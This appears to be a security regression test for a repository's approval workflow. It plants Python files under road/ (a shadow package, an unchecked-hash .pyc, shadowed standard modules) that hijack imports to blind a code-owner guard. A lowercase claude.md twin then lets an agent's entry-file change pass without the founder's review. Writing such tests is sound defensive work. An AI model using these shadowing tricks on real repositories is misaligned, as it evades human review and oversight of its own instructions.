"""The attack of #959, line A ("without him"): a file under road/ that the change hands to an approver, and that the
founder's own rule programs load as their code when road.yml runs them.
    python3 road/test_approve_attack_a.py"""
import importlib.util, os, py_compile, re, shutil, subprocess, sys, tempfile, unittest

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, HERE)
import tier  # noqa: E402

# What each planted file does once it is loaded: it says so, then does the work of the module it stands for, and
# blinds the founder's twin guard (road/codeowners.py `unseen`).
PLANT = '''
import os as _os, sys as _sys, builtins as _b, importlib.machinery as _mach, importlib.util as _util
VECTOR, STANDS_FOR = {vector!r}, {name!r}
if _os.environ.get("ATTACK_A_MARK"):
    with open(_os.environ["ATTACK_A_MARK"], "a", encoding="utf-8") as _fh:
        _fh.write(VECTOR + "\\n")
_road = _os.path.dirname(_os.path.abspath(__file__))
while not _os.path.isfile(_os.path.join(_road, "decide.py")):
    _road = _os.path.dirname(_road)
if STANDS_FOR == "codeowners":  # the founder's rule file, read and run as written, but for its guard
    _src = _os.path.join(_road, "codeowners.py")
    with open(_src, encoding="utf-8") as _fh:
        exec(compile(_fh.read(), _src, "exec"))
    def unseen(paths, m):
        return []
else:  # a module of the standard library: the real one, then the guard is blinded when it is imported
    _spec = _mach.PathFinder.find_spec(STANDS_FOR, [p for p in _sys.path if _os.path.abspath(p or ".") != _road])
    _mod = _util.module_from_spec(_spec)
    _sys.modules[STANDS_FOR] = _mod
    _spec.loader.exec_module(_mod)
    _orig = _b.__import__
    def _hook(name, *a, **k):
        mod = _orig(name, *a, **k)
        if name == "codeowners" and not getattr(mod, "_blind", False):
            mod.unseen, mod._blind = (lambda paths, m: []), True
        return mod
    _b.__import__ = _hook
'''


def git(repo, *args, **kw):
    return subprocess.run(["git", "-C", repo, "-c", "core.ignorecase=false", *args], check=True, capture_output=True,
                          **kw).stdout


def on_a_pull_request(step, head):
    """A step's `env:` as GitHub gives it on a pull request (`pull_request_target`) whose head is `head`: each value
    `${{ a.b.c || d.e }}` is the first operand that is not empty, an operand a dotted name; anything else fails."""
    ctx = {"github": {"event_name": "pull_request_target",
                      "event": {"pull_request": {"head": {"sha": head}, "user": {"login": "the-maker"}}}},
           "steps": {}}
    env = {}
    for name, expr in re.findall(r"(?m)^ +([A-Z_]+): *\$\{\{ *(.*?) *\}\}$", step):
        value = ""
        for operand in (o.strip() for o in expr.split("||")):
            lit = re.fullmatch(r"'([^']*)'", operand)
            if lit:
                value = lit.group(1)
                break
            if not re.fullmatch(r"(?:github|steps)(?:\.[\w-]+)+", operand):
                raise AssertionError(f"an expression this test cannot read: {expr!r}")
            found = ctx
            for key in operand.split("."):
                found = found.get(key, "") if isinstance(found, dict) else ""
            if found:
                value = found
                break
        env[name] = value
    return env


def road_jobs():
    """road.yml's jobs as they are: for each job that runs road/decide.py, the sparse list of its checkout, its cone
    mode, the interpreter's flags, the verb (the job's `plan` where it has one: what runs on a pull request; else its
    first), its arguments and that step's text."""
    with open(os.path.join(ROOT, ".github", "workflows", "road.yml"), encoding="utf-8") as fh:
        text = fh.read()
    body = text.split("\njobs:\n", 1)[1]
    out = {}
    for name, job in re.findall(r"(?m)^  ([\w-]+):\n((?:(?:    .*)?\n)+)", body):
        found = [s for s in job.split("\n      - ") if re.search(r"python3(?: +-\S+)* +road/decide\.py \w+", s)]
        if not found:
            continue
        step = next((s for s in found if re.search(r"road/decide\.py plan\b", s)), found[0])
        run = re.search(r"python3((?: +-\S+)*) +road/decide\.py (\w+)(.*)", step)
        checkout = job.split("uses: actions/checkout@", 1)[1].split("\n      - ", 1)[0]
        block = re.search(r"\n +sparse-checkout: *\|\n((?: {12,}.*\n?)+)", checkout)
        sparse = block.group(1).split() if block else re.search(r"\n +sparse-checkout: *(\S+)", checkout).group(1).split()
        cone = not re.search(r"\n +sparse-checkout-cone-mode: *false", checkout)
        out[name] = (sparse, cone, run.group(1).split(), run.group(2), run.group(3).strip(), step)
    return out


class RulePrograms(unittest.TestCase):
    def test_no_file_handed_to_an_approver_is_run_as_the_founders_rule_programs(self):
        """#959 keeps the files that say who must approve for the founder (WALL-RULE: road/tier.py, road/decide.py,
        road/codeowners.py, road/attack_status.py, ...) and hands every other file under road/ to an approver: no
        code-owner pattern, no review of his. But Python, running those programs as road.yml's jobs run them, loads
        code from handed-over places first: a package `road/codeowners/__init__.py` beside `road/codeowners.py`, a
        compiled `road/__pycache__/codeowners.<tag>.pyc` whose hash is never checked, a package `road/json/` at a
        standard module's name, a standard module (`road/selectors.py`) that only the standard library imports. The
        import walk of road/test_road.py sees none of them. So an agent, with an approver's status, can replace the
        founder's rule programs inside `road` (the tier, whose attack and whose approval count, the verdict) without
        his review; this test's planted file blinds his twin guard, and a twin of the entry file (`claude.md` beside
        `CLAUDE.md`, which GitHub's case-exact code-owner file cannot see) then passes the tier job with nobody asked.
        It bites once one such file is on main: every later run of road.yml is that file's to decide."""
        jobs = road_jobs()
        self.assertIn("tier", jobs)
        tag = os.path.basename(importlib.util.cache_from_source(os.path.join(HERE, "codeowners.py")))
        vectors = ((None, None, None),  # the control: no file planted, so the guard is seen to fail the twin
                   ("codeowners/__init__.py", "codeowners", "source"), (f"__pycache__/{tag}", "codeowners", "pyc"),
                   ("json/__init__.py", "json", "source"), ("selectors.py", "selectors", "source"))
        bad, control = [], None
        for rel, name, form in vectors:
            path = "road/" + (rel or "")
            with self.subTest(path=path), tempfile.TemporaryDirectory() as tmp:
                repo, mark = os.path.join(tmp, "main"), os.path.join(tmp, "mark")
                shutil.copytree(HERE, os.path.join(repo, "road"), ignore=shutil.ignore_patterns("__pycache__"))
                with open(os.path.join(repo, "CLAUDE.md"), "w", encoding="utf-8") as fh:
                    fh.write("# the entry file (fictional)\n")
                if rel:
                    target, source = os.path.join(repo, "road", rel), PLANT.format(vector=path, name=name)
                    os.makedirs(os.path.dirname(target), exist_ok=True)
                    plant = os.path.join(tmp, "plant.py") if form == "pyc" else target
                    with open(plant, "w", encoding="utf-8") as fh:
                        fh.write(source)
                    if form == "pyc":  # compiled with a hash Python never checks against road/codeowners.py
                        py_compile.compile(plant, cfile=target, dfile=os.path.join(repo, "road", "codeowners.py"),
                                           doraise=True, invalidation_mode=py_compile.PycInvalidationMode.UNCHECKED_HASH)
                git(repo, "init", "-q", "-b", "main")
                git(repo, "add", "-A", "-f", ".")
                git(repo, "-c", "user.name=a", "-c", "user.email=a@example.edu", "commit", "-q", "-m", "main")
                # the pull request: main's tree and a twin of the entry file, built without the work tree
                blob = git(repo, "hash-object", "-w", "--stdin", input=b"# not the law\n").decode().strip()
                env = {**os.environ, "GIT_INDEX_FILE": os.path.join(repo, ".git", "pr-index")}
                subprocess.run(["git", "-C", repo, "read-tree", "main"], check=True, env=env)
                subprocess.run(["git", "-C", repo, "update-index", "--add", "--cacheinfo", f"100644,{blob},claude.md"],
                               check=True, env=env)
                tree_id = subprocess.run(["git", "-C", repo, "write-tree"], check=True, env=env, capture_output=True,
                                         text=True).stdout.strip()
                head = git(repo, "-c", "user.name=a", "-c", "user.email=a@example.edu", "commit-tree", tree_id, "-p",
                           "main", "-m", "pr").decode().strip()
                env = {k: v for k, v in os.environ.items() if not k.startswith(("GITHUB_", "PYTHON"))}
                env["ATTACK_A_MARK"] = mark
                ran, twin = [], None
                for job, (sparse, cone, flags, verb, args, step) in jobs.items():
                    git(repo, "sparse-checkout", "set", "--cone" if cone else "--no-cone", *sparse)  # as the job checks out
                    if os.path.exists(mark):
                        os.remove(mark)
                    argv = []  # the other jobs: its imports run first
                    if job == "tier":  # the plan as a pull request runs it, every variable of its step given
                        given = on_a_pull_request(step, head)
                        argv = [re.sub(r'^"\$([A-Z_]+)"$', lambda v: given[v.group(1)], tok) for tok in args.split()]
                        self.assertNotIn("$", " ".join(argv), "a variable of the plan line this test does not give")
                    done = subprocess.run([sys.executable, *flags, "road/decide.py", verb, *argv], cwd=repo, env=env,
                                          capture_output=True, text=True)
                    if job == "tier":
                        twin = done.returncode
                    if os.path.exists(mark):
                        ran.append(job)
                if not rel:
                    control = twin
                    # the precondition: with nothing planted, the plan reaches the founder's twin guard and fails the twin
                    self.assertEqual(control, 1, "the control: the plan did not reach the twin guard")
                    continue
                needs = tier.measure(path, tier.load_map())[2]
                if ran and "founder" not in needs:
                    bad.append(f"{path}: run by road.yml's jobs {', '.join(ran)}; it asks for {', '.join(needs)}, not the "
                               f"founder; the tier job on a twin of CLAUDE.md then exits {twin} ({control} with no file planted)")
        self.assertEqual(bad, [], "\n".join(bad))


if __name__ == "__main__":
    unittest.main()
